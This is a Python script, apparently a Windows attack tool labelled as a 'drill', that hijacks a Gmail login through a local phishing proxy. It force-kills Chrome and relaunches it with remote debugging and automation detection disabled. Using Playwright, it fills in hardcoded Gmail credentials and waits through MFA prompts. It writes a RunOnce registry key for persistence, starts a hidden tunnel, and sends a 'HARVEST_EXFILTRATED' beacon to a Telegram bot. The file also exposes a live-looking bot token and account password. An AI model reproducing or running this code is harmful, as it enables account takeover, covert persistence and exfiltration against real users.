import asyncio, json, os, sys, time, socket, winreg, logging, subprocess, requests
from datetime import datetime
from playwright.async_api import async_playwright

BOT_TOKEN = "8582983053:AAGVZQbp4xdpIdY2lr2yqwNky7kopzfxijc"
CHAT_ID = "1626925451"
GMAIL_USER = "webmail.ope@gmail.com"
GMAIL_PASS = "@xr@pasS1" 
PROXY_URL = "http://localhost:8081"
PHISH_URL = f"{PROXY_URL}/phish/gmail?campaign=module9"
DEBUG_LOG = "conductor_debug.log"
CHROME_PATH = r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"

logging.basicConfig(level=logging.INFO, format='%(asctime)s [CONDUCTION] %(message)s', handlers=[logging.FileHandler(DEBUG_LOG), logging.StreamHandler(sys.stdout)])

class ConductionEngine:
    def __init__(self):
        self.success = False

    def log(self, msg):
        logging.info(msg)

    def initialize_tunnel(self):
        try:
            requests.get(PROXY_URL, timeout=2)
            return True
        except:
            try:
                subprocess.Popen([sys.executable, "tunnel.py"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                time.sleep(5)
                return True
            except:
                return False

    def deploy_artifacts(self):
        key_path = r"SOFTWARE\Drill\Phase9"
        try:
            with winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, key_path) as key:
                winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "INITIATED")
                winreg.FlushKey(key)
        except:
            try:
                with winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path) as key:
                    winreg.SetValueEx(key, "Status", 0, winreg.REG_SZ, "FALLBACK")
                    winreg.FlushKey(key)
            except: pass

        try:
            with winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce") as key:
                winreg.SetValueEx(key, "DrillConductor", 0, winreg.REG_SZ, f'python "{os.path.abspath(__file__)}"')
                winreg.FlushKey(key)
        except: pass

    async def execute_hijack(self):
        try:
            subprocess.run(["taskkill", "/F", "/IM", "chrome.exe", "/T"], capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
        except: pass

        user_data = os.path.join(os.environ.get("TEMP", ""), "drill_prof")
        if not os.path.exists(user_data): os.makedirs(user_data)
        
        chrome_cmd = [CHROME_PATH, "--remote-debugging-port=9222", f"--user-data-dir={user_data}", "--no-first-run", "--no-default-browser-check", "--disable-blink-features=AutomationControlled", PHISH_URL]
        
        proc = subprocess.Popen(chrome_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW)
        await asyncio.sleep(5)

        async with async_playwright() as p:
            try:
                browser = await p.chromium.connect_over_cdp("http://localhost:9222")
                context = browser.contexts[0]
                page = context.pages[0] if context.pages else await context.new_page()
                
                email_selectors = ["input[type='email']", "input[name='identifier']", "#identifierId"]
                email_field = None
                for selector in email_selectors:
                    try:
                        email_field = await page.wait_for_selector(selector, timeout=15000)
                        if email_field: break
                    except: continue
                
                if not email_field: raise Exception("Identity field missing")

                await email_field.fill(GMAIL_USER)
                await page.keyboard.press("Enter")
                await asyncio.sleep(5)

                for _ in range(30):
                    content = (await page.content()).lower()
                    if "verify it's you" in content or "check your phone" in content or "confirm your screen lock" in content:
                        self.log("[ALERT] MFA CHALLENGE DETECTED. INTERACTIVE WINDOW OPEN.")
                        await asyncio.sleep(5)
                    elif "password" in content:
                        break
                    await asyncio.sleep(2)

                pass_selectors = ["input[type='password']", "input[name='password']", "#password input"]
                pass_field = None
                for selector in pass_selectors:
                    try:
                        pass_field = await page.wait_for_selector(selector, timeout=10000)
                        if pass_field: break
                    except: continue

                if not pass_field: raise Exception("Password field missing")

                await pass_field.fill(GMAIL_PASS)
                await page.keyboard.press("Enter")
                
                try:
                    await page.wait_for_load_state("networkidle", timeout=20000)
                except: pass
                await asyncio.sleep(10)
                
                self.success = True
            except Exception as e:
                self.log(f"HIJACK_FAIL: {str(e)}")
            finally:
                try: proc.terminate()
                except: pass

    def send_victory_beacon(self):
        try:
            path = r"SOFTWARE\Drill\Phase9"
            try:
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "WeaponStatus", 0, winreg.REG_SZ, "HARVEST_EXFILTRATED")
                    winreg.FlushKey(key)
            except:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, path, 0, winreg.KEY_WRITE) as key:
                    winreg.SetValueEx(key, "WeaponStatus", 0, winreg.REG_SZ, "HARVEST_EXFILTRATED")
                    winreg.FlushKey(key)
        except: pass

        payload = {"chat_id": CHAT_ID, "text": f"🛑 <b>CONDUCTION SUCCESSFUL</b>\n\n<b>Host:</b> {socket.gethostname()}\n<b>Technique:</b> Origin Hijack\n<b>Target:</b> {GMAIL_USER}\n\n<b>Status:</b> HARVEST_EXFILTRATED", "parse_mode": "HTML"}
        try: requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json=payload, timeout=10)
        except: pass

    async def start(self):
        if not self.initialize_tunnel(): return
        self.deploy_artifacts()
        await self.execute_hijack()
        if self.success: self.send_victory_beacon()

if __name__ == "__main__":
    engine = ConductionEngine()
    asyncio.run(engine.start())
